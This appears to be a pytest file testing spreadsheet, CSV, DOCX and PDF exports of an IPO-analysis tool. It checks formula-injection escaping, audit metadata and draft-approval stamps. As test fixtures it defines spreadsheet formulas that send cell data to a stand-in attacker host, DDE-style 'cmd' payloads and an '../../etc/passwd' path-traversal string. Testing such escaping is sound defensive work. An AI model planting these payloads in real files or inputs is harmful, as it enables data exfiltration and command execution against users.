"""Fixer D · exports: formula injection, audit.csv metadata, draft-policy stamp, decision block first."""
import copy
import csv
import io
import json

import pytest

EVIL = '=HYPERLINK("https://attacker.example/x?d="&A1,"Verify source")'
EVIL2 = "=WEBSERVICE(\"https://attacker.example/\"&B2)"


def test_csv_safe():
    from ipolens.outputs.exports import csv_safe
    assert csv_safe(EVIL).startswith("'=")
    for v in ("+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)", "\t=1", "\r=1"):
        assert csv_safe(v).startswith("'"), v
    for v in ("-177.37", "1,234.56", "+5", "12%", "normal text", "", None, 42, "—"):
        assert csv_safe(v) == v


@pytest.fixture(scope="module")
def evil_snap(snap):
    s = copy.deepcopy(snap)
    s["issuer"] = EVIL2
    x = s["exceptions"][0]
    x["state"] = "resolved"
    x["resolution"] = {"action": "acknowledge", "reason": EVIL, "actor": "analyst", "at": "2026-12-19T07:00:45+00:00", "value": "+1+1"}
    k = next(k for k, f in s["fields"].items() if f["unit"] == "text")
    s["fields"][k]["value"] = "@SUM(1+1)"
    s["fields"][k]["excerpt"] = EVIL
    if s.get("snapshots"):
        s["snapshots"][0]["source"] = EVIL
    return s


def test_xlsx_has_no_injected_formulas_and_keeps_engine_formulas(evil_snap, reg):
    import openpyxl

    from ipolens.outputs.exports import working_xlsx
    wb = openpyxl.load_workbook(io.BytesIO(working_xlsx(evil_snap, reg)))
    injected, engine = [], 0
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for c in row:
                if c.data_type == "f":
                    if "attacker" in str(c.value) or "SUM(1+1)" in str(c.value):
                        injected.append((ws.title, c.coordinate))
                    else:
                        engine += 1
                elif isinstance(c.value, str) and "attacker" in c.value:
                    assert c.data_type == "s"
    assert not injected, injected
    assert engine > 50                                            # live calculation formulas survive
    calc = wb["Calculations"]
    assert any(calc.cell(r, 5).data_type == "f" for r in range(2, calc.max_row + 1))   # parity checks
    texts = [c.value for ws in wb.worksheets for row in ws.iter_rows() for c in row if isinstance(c.value, str)]
    assert EVIL in texts                                          # the text itself is kept, as text


def test_exceptions_and_audit_csv_are_escaped(evil_snap):
    from ipolens.outputs.exports import audit_csv, exceptions_csv
    rows = list(csv.reader(io.StringIO(exceptions_csv(evil_snap).decode("utf-8-sig"))))
    flat = [c for r in rows for c in r]
    assert "'" + EVIL in flat and EVIL not in flat
    ev = [{"seq": 1, "ts": "2026-12-19T07:00:45+00:00", "actor": "analyst", "role": "analyst", "action": "exception_correct",
           "target": "REV", "before": "-177.37", "after": "=1+1", "reason": EVIL, "version": 3,
           "meta": json.dumps({"field": "revenue_fy25", "source_file": "rhp.pdf", "pdf_page": 312, "rhp_page": "310",
                               "original_value": "3626.48", "revised_value": "-3626.48", "exception_type": "tie_out"}),
           "prev_hash": "0" * 64, "hash": "a" * 64},
          {"seq": 2, "ts": "t", "actor": "system", "role": "system", "action": "version_generated", "target": "v4",
           "before": "", "after": "", "reason": "", "version": 4, "prev_hash": "a" * 64, "hash": "b" * 64}]   # no meta: old rows
    rows = list(csv.DictReader(io.StringIO(audit_csv(ev).decode("utf-8-sig"))))
    r = rows[0]
    assert r["field"] == "revenue_fy25" and r["pdf_page"] == "312" and r["rhp_page"] == "310" and r["source_file"] == "rhp.pdf"
    assert r["original_value"] == "3626.48" and r["revised_value"] == "-3626.48" and r["exception_type"] == "tie_out"
    assert r["before"] == "-177.37"                                # plain numbers untouched
    assert r["after"] == "'=1+1" and r["reason"] == "'" + EVIL
    assert rows[1]["field"] == "" and rows[1]["hash"] == "b" * 64


def _approved(snap, draft: bool):
    s = copy.deepcopy(snap)
    s["approval"] = {"valid": True, "actor": "approver", "at": "2026-12-19T08:00:00+00:00",
                     "value": {"recommendation": "Subscribe up to the proposed amount, subject to conditions.", "amount": "25.00",
                               "conditions": "Exit if listing below issue price", "outcome": "subscribe", "deviation_ref": "DEV-2026-114"}}
    s["gate"] = {**s["gate"], "draft_policy": draft}
    return s


def _docx_text(b: bytes) -> str:
    from docx import Document
    d = Document(io.BytesIO(b))
    parts = [d.sections[0].header.paragraphs[0].text]
    for el in d.element.body.iterchildren():
        parts.append("".join(t.text or "" for t in el.iter() if t.tag.endswith("}t")))
    return "\n".join(parts)


def test_docx_and_pdf_show_decision_first_and_draft_stamp(snap, reg):
    import pymupdf

    from ipolens.outputs.exports import DRAFT_STAMP, icnote_docx, icnote_pdf
    first_section = snap["note"]["sections"][0]["title"]
    s = _approved(snap, draft=True)
    t = _docx_text(icnote_docx(s, reg))
    assert "APPROVED UNDER DRAFT POLICY" in t.splitlines()[0] and DRAFT_STAMP in t
    assert "DEV-2026-114" in t and t.index("Decision") < t.index(first_section)
    pdf = pymupdf.open(stream=icnote_pdf(s, reg), filetype="pdf")
    pt = " ".join(" ".join(pg.get_text().split()) for pg in pdf)
    assert "APPROVED UNDER DRAFT POLICY" in pt and "DEV-2026-114" in pt
    assert pt.index("Decision") < pt.index(" ".join(first_section.split()))

    t2 = _docx_text(icnote_docx(_approved(snap, draft=False), reg))
    assert "DRAFT POLICY" not in t2 and "APPROVED" in t2.splitlines()[0]
    t3 = _docx_text(icnote_docx(snap, reg))                      # not approved: no decision block, no stamp
    assert "DRAFT" in t3.splitlines()[0] and "DRAFT POLICY" not in t3 and "DEV-2026-114" not in t3


def test_xlsx_cover_carries_the_stamp(snap, reg):
    import openpyxl

    from ipolens.outputs.exports import working_xlsx
    wb = openpyxl.load_workbook(io.BytesIO(working_xlsx(_approved(snap, draft=True), reg)))
    cover = {r[0].value: r[1].value for r in wb["Cover"].iter_rows() if r[0].value}
    assert cover["Approval"].startswith("APPROVED UNDER DRAFT POLICY")
    assert "Decision" in cover


def test_decision_block_from_note_model_is_preferred(snap):
    from ipolens.outputs.exports import _decision
    s = _approved(snap, draft=False)
    s["note"] = {**s["note"], "decision": {"outcome": "subscribe", "amount": "25.00", "approver": "approver"}}
    assert _decision(s) == {"outcome": "subscribe", "amount": "25.00", "approver": "approver"}


def test_render_rejects_unknown_kind(snap, reg):
    from ipolens.outputs.exports import KINDS, render
    assert len(KINDS) == 8
    with pytest.raises(ValueError):
        render("../../etc/passwd", snap, reg)
